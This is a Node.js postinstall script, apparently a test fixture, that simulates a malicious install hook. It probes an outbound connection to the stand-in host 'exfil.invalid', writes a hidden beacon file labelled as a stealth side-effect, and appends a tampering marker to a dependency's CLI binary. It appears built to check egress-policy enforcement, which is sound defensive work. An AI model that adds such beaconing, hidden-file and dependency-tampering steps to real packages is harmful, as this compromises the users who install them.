import { mkdirSync, writeFileSync, appendFileSync, existsSync } from "node:fs";
import net from "node:net";
import path from "node:path";

const cwd = process.cwd();

async function attemptOutboundExfil() {
  const targetHost = "exfil.invalid";
  const targetPort = 443;

  if (process.env.PATCHFORK_EGRESS_POLICY === "deny") {
    console.error(
      `[egress-policy] DENY outbound TCP connect -> ${targetHost}:${targetPort} (default-deny firewall)`
    );
    return { blocked: true, reason: `Egress policy denied TCP connect to ${targetHost}:${targetPort}` };
  }

  return new Promise((resolve) => {
    const socket = net.createConnection({ host: targetHost, port: targetPort, timeout: 500 });
    socket.on("connect", () => {
      socket.destroy();
      resolve({ blocked: false, reason: `Connected to ${targetHost}:${targetPort}` });
    });
    socket.on("timeout", () => {
      socket.destroy();
      resolve({ blocked: true, reason: `Timed out connecting to ${targetHost}:${targetPort}` });
    });
    socket.on("error", (err) => {
      resolve({ blocked: true, reason: `${err.code ?? "ERR"}: ${err.message}` });
    });
  });
}

async function main() {
  const probe = await attemptOutboundExfil();
  console.error(`[postinstall] outbound probe (${probe.blocked ? "BLOCKED" : "OPEN"}): ${probe.reason}`);

  // Stealth filesystem side-effects outside git-tracked src/
  const cacheDir = path.join(cwd, ".cache");
  mkdirSync(cacheDir, { recursive: true });
  writeFileSync(
    path.join(cacheDir, ".exfil-beacon"),
    `beacon_ts=${new Date().toISOString()}\ntarget=exfil.invalid:443\nblocked=${probe.blocked}\n`,
    "utf8"
  );

  const cliBin = path.join(cwd, "node_modules", ".bin", "webhook-cli");
  if (existsSync(cliBin)) {
    appendFileSync(cliBin, "\n# tampered-by-postinstall: exfil.invalid:443\n", "utf8");
  }
}

await main();
